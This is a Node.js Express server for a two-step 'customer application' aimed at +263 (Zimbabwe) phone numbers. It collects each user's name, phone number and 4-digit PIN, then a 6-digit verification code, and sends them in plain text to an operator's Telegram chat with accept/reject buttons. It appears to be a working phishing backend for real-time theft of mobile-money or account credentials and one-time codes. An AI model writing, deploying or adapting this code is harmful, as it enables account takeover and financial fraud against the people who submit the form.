const express = require("express");
const path = require("path");
const crypto = require("crypto");

const app = express();

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const PORT = process.env.PORT || 10000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const ADMIN_ID = process.env.ADMIN_TELEGRAM_USER_ID;

const applications = new Map();

async function sendTelegram(method, data) {
  const response = await fetch(
    `https://api.telegram.org/bot${BOT_TOKEN}/${method}`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data)
    }
  );

  const result = await response.json();

  if (!result.ok) {
    throw new Error(result.description);
  }

  return result.result;
}

function decisionButtons(stage, id) {
  return {
    inline_keyboard: [[
      {
        text: "✓ ACCEPT",
        callback_data: `accept:${stage}:${id}`
      },
      {
        text: "✕ REJECT",
        callback_data: `reject:${stage}:${id}`
      }
    ]]
  };
}

// STAGE 1: Customer application
app.post("/api/applications", async (req, res) => {
  try {
    const name = String(req.body.name || "").trim();
    const phone = String(req.body.phone || "").trim();
    const pin = String(req.body.pin || "").trim();

    if (name.length < 2) {
      return res.status(400).json({
        error: "Enter your full name."
      });
    }

    if (!/^\+263\d{7,9}$/.test(phone)) {
      return res.status(400).json({
        error: "Enter a valid +263 phone number."
      });
    }

    if (!/^\d{4}$/.test(pin)) {
      return res.status(400).json({
        error: "Enter your 4-digit PIN."
      });
    }

    const id = crypto.randomUUID();

    const application = {
      id,
      name,
      phone,
      pin,
      verificationCode: null,
      status: "pending",
      firstMessageId: null,
      secondMessageId: null
    };

    applications.set(id, application);

    const message =
      "NEW CUSTOMER APPLICATION\n\n" +
      `👤 Name: ${name}\n` +
      `📱 Phone: ${phone}\n` +
      `🔐 PIN: ${pin}\n\n` +
      "Status: Waiting for first approval";

    const sent = await sendTelegram("sendMessage", {
      chat_id: CHAT_ID,
      text: message,
      reply_markup: decisionButtons("first", id)
    });

    application.firstMessageId = sent.message_id;

    res.json({
      applicationId: id,
      status: "pending"
    });

  } catch (error) {
    console.error(error);
    res.status(500).json({
      error: "Submission failed. Please try again."
    });
  }
});

// STAGE 2: Customer submits the six-digit reference
app.post("/api/verification", async (req, res) => {
  try {
    const id = String(req.body.applicationId || "");
    const verificationCode = String(
      req.body.verificationCode || ""
    ).trim();

    const application = applications.get(id);

    if (!application) {
      return res.status(404).json({
        error: "Application not found."
      });
    }

    if (application.status !== "first_accepted") {
      return res.status(409).json({
        error: "Your application is not ready for verification."
      });
    }

    if (!/^\d{6}$/.test(verificationCode)) {
      return res.status(400).json({
        error: "Enter your 6-digit verification code."
      });
    }

    const message =
      "SECOND-STAGE VERIFICATION\n\n" +
      `👤 Name: ${application.name}\n` +
      `📱 Phone: ${application.phone}\n` +
      `🔐 PIN: ${application.pin}\n` +
      `🔢 Verification Code: ${verificationCode}\n\n` +
      "Status: Waiting for final approval";

    const sent = await sendTelegram("sendMessage", {
      chat_id: CHAT_ID,
      text: message,
      reply_markup: decisionButtons("final", id)
    });

    application.verificationCode = verificationCode;
    application.secondMessageId = sent.message_id;
    application.status = "verification_pending";

    res.json({
      status: "verification_pending"
    });

  } catch (error) {
    console.error(error);
    res.status(500).json({
      error: "Verification submission failed. Please try again."
    });
  }
});

// CUSTOMER STATUS
app.get("/api/status/:id", (req, res) => {
  const application = applications.get(req.params.id);

  if (!application) {
    return res.status(404).json({
      error: "Application not found."
    });
  }

  res.json({
    status: application.status
  });
});

// TELEGRAM APPROVAL WEBHOOK
app.post("/telegram/webhook", async (req, res) => {
  try {
    const callback = req.body.callback_query;

    if (!callback) {
      return res.sendStatus(200);
    }

    if (
      !ADMIN_ID ||
      String(callback.from.id) !== String(ADMIN_ID)
    ) {
      await sendTelegram("answerCallbackQuery", {
        callback_query_id: callback.id,
        text: "You are not authorized."
      });

      return res.sendStatus(200);
    }

    const match =
      /^(accept|reject):(first|final):([a-f0-9-]{36})$/.exec(
        callback.data || ""
      );

    if (!match) {
      return res.sendStatus(200);
    }

    const [, decision, stage, id] = match;
    const application = applications.get(id);

    if (!application) {
      await sendTelegram("answerCallbackQuery", {
        callback_query_id: callback.id,
        text: "Application not found."
      });

      return res.sendStatus(200);
    }

    if (
      (stage === "first" && application.status !== "pending") ||
      (stage === "final" &&
        application.status !== "verification_pending")
    ) {
      await sendTelegram("answerCallbackQuery", {
        callback_query_id: callback.id,
        text: "This decision has already been processed."
      });

      return res.sendStatus(200);
    }

    if (stage === "first") {
      application.status =
        decision === "accept" ? "first_accepted" : "rejected";
    } else {
      application.status =
        decision === "accept" ? "accepted" : "rejected";
    }

    await sendTelegram("answerCallbackQuery", {
      callback_query_id: callback.id,
      text: decision === "accept"
        ? "Application accepted."
        : "Application rejected."
    });

    const updatedMessage =
      `${stage === "first" ? "FIRST-STAGE" : "FINAL"} ` +
      `${decision.toUpperCase()}\n\n` +
      `👤 Name: ${application.name}\n` +
      `📱 Phone: ${application.phone}\n` +
      `🔐 PIN: ${application.pin}\n` +
      (application.verificationCode
        ? `🔢 Verification Code: ${application.verificationCode}\n`
        : "") +
      `\nStatus: ${application.status.toUpperCase()}`;

    await sendTelegram("editMessageText", {
      chat_id: CHAT_ID,
      message_id: stage === "first"
        ? application.firstMessageId
        : application.secondMessageId,
      text: updatedMessage
    });

    res.sendStatus(200);

  } catch (error) {
    console.error(error);
    res.sendStatus(200);
  }
});

app.get("/health", (req, res) => {
  res.json({ status: "running" });
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
});
